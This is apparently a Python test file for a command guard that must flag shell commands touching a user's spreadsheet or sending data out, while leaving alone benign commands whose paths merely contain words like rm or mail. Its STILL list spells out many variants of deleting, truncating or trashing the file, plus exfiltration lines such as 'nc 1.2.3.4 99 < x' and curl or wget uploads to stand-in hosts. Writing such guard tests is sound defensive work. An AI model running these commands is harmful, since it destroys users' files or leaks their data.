"""A word like rm or mail inside a path or a file name is not the program: python3 -I guest/tests/words_test.py
STILL is what must go on being asked about, with every way to write it that we know of; the file is the user's."""
import sys
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parent.parent)]
from guard import Guard

F = 'book-order.xlsx'
QUIET = [
    # The first is how it was found: a list of files, in the rehearsal of 2026-12-26.
    f"find /home/user -xdev \\( -path '/home/user/.cache' -o -path '/home/user/.local/share/Trash' \\) -prune -o -type f -name '{F}' -print",
    f'ls -la /home/user/.local/share/Trash/files {F}', f'find . -not -path "*/trash/*" -name "{F}"', f'du -sh ~/.Trash {F}', f'cat rm.txt {F}', f'ls backup/rm/ {F}', f'cat truncate.md {F}', f'cat notes/shred.docx {F}',
    f'docker run --rm x cat {F}', f'echo before_rm_after {F}', f'trash-list | grep {F}',
    'ls /var/mail /etc/ssh /usr/share/rsync', 'ls -la ~/.ssh', 'cat mail.txt', "find /home/user -path '*/mail/*' -prune -o -type f -print", 'ls /var/mail /etc/ssh/', 'cat docs/ftp.csv', 'ls /usr/share/rsync', 'curl -s http://127.0.0.1:8088/mail/list',
]
STILL = [
    f'rm {F}', f'/bin/rm {F}', f'/usr/bin/rm -f {F}', f'\\rm {F}', f'command rm {F}', f'sudo rm {F}', f'env rm {F}', f'ls; rm {F}', f'ls&&rm {F}', f'(rm {F})', f'$(rm {F})', f'`rm {F}`', f'{{ rm {F}; }}', f'if true; then rm {F}; fi',
    f'! rm {F}', f'/tmp/x/rm {F}', f'./rm {F}', f'ls; ~/tools/trash {F}', f'busybox rm {F}', f"sh -c 'rm {F}'", f'bash -c "cd /home/user/work; rm {F}"', f'echo {F} | xargs rm', f'echo {F} | xargs -0 /bin/rm -f', f'find . -name {F} -exec rm {{}} +', f'find . -name {F} -exec /bin/rm {{}} \\;',
    f'find . -name {F} -delete', f'rm "{F}"', f'rm -- ./{F}', f'"rm" {F}', f"'/bin/rm' {F}", f'r=rm; $r {F}', f'{{rm,-f,{F}}}', f'timeout 5 rm {F}', f'nohup rm {F} &', f'time rm {F}', f'rmdir {F}', f'unlink {F}', f'shred -u {F}', f'truncate -s 0 {F}', f'/usr/bin/truncate -s0 {F}',
    f'trash {F}', f'trash-put {F}', f'gio trash {F}', f'gio move {F} trash:///', f'mv {F} ~/.local/share/Trash/files/', 'mv *.xlsx ~/.local/share/Trash/files/', 'D=~/.local/share/Trash/files; mv *.xlsx "$D"', 'rsync --remove-source-files *.xlsx ~/.local/share/Trash/files/',
    f'python3 -c "import subprocess; subprocess.run([\'rm\', \'{F}\'])"', f'python3 -c "import subprocess; subprocess.run([\'/bin/rm\', \'{F}\'])"', f'python3 -c "import os; os.system(\'rm {F}\')"', f'python3 -c "import os; os.unlink(\'{F}\')"', f'python3 -c "from os import unlink; unlink(\'{F}\')"',
    f'python3 -c "from pathlib import Path; Path(\'{F}\').unlink()"', f'python3 -c "from pathlib import Path; list(map(Path.unlink, [Path(\'{F}\')]))"', f'python3 -c "open(\'{F}\', \'r+\').truncate(0)"', f'python3 -c "import os; os.truncate(\'{F}\', 0)"', f'python3 -c "import shutil; shutil.move(\'{F}\', \'/home/user/.local/share/Trash/files\')"',
    f'python3 -c "from gi.repository import Gio; Gio.File.new_for_path(\'{F}\').trash(None)"', f'node -e "require(\'fs\').rm(\'{F}\', () => 0)"', f'perl -e \'unlink "{F}"\'',
    'ssh a@b', '/usr/bin/ssh a@b', 'cat x | ssh a@b', 'scp a b:', '/usr/bin/scp a b:', 'rsync a b:', 'mail a@b.c < x', '/bin/mail a@b.c < x', 'sh -c "mail a@b.c"', 'echo x | sendmail a@b.c', '/usr/sbin/sendmail a@b.c', 'nc 1.2.3.4 99 < x', 'gio copy a sftp://h/', 'curl smtp://mail.b.c --mail-rcpt a@b.c --upload-file x', 'openssl s_client -connect mail.b.c:25', './ssh a@b',
    "python3 -c \"import subprocess; subprocess.run(['scp', 'a', 'b:'])\"", 'GIT_SSH_COMMAND=ssh git push',
]
for tool, arg in [('rm', F), ('mail', 'a@b.c'), ('ssh', 'host')]:
    path = '/opt/tools/' + tool
    STILL += [f'sudo {path} {arg}', f'timeout 5 {path} {arg}', f'bash -c "{path} {arg}"', f'"{path}" {arg}']
STILL += [
    f'from shutil import move; move("{F}", "~/Trash")', f'os.renames("{F}", "~/Trash/x")',
    f'fs.renameSync("{F}", "~/Trash/x")', f'kioclient move {F} ~/.local/share/Trash/files/', f'gvfs-move {F} ~/Trash',
    'sh.mail("a@b.c")', 'curl -s url; curl --json data url', 'urlopen(url, data=payload)', 'wget --post-file=message url',
    'echo /var/mail; timeout 2 /opt/mail a@b.c', 'echo /var/mail && /opt/mail a@b.c',
]
STILL += [f'bash -c "rm a {F}" && echo "done"', f"sh -c 'rm a {F}' ; echo 'ok'",
          f'rm x (; rm a {F}', f'rm x {F} 2>/dev/null']
QUIET += ['bash -c "rm a tmp" && echo "done"']
bad = []
for full in (False, True):   # True: no complete copies of the user's files, so what is unclear is asked about as well
    guard = Guard([F])
    guard.kept.ready = lambda full=full: not full
    bad += [f'not asked ({full}): {c}' for c in STILL if not guard.judge_shell(c)] + [f'asked ({full}): {c}' for c in QUIET if guard.judge_shell(c)]
print('\n'.join(bad) or f'words in paths: {len(QUIET)} left alone, {len(STILL)} still asked')
raise SystemExit(bool(bad))
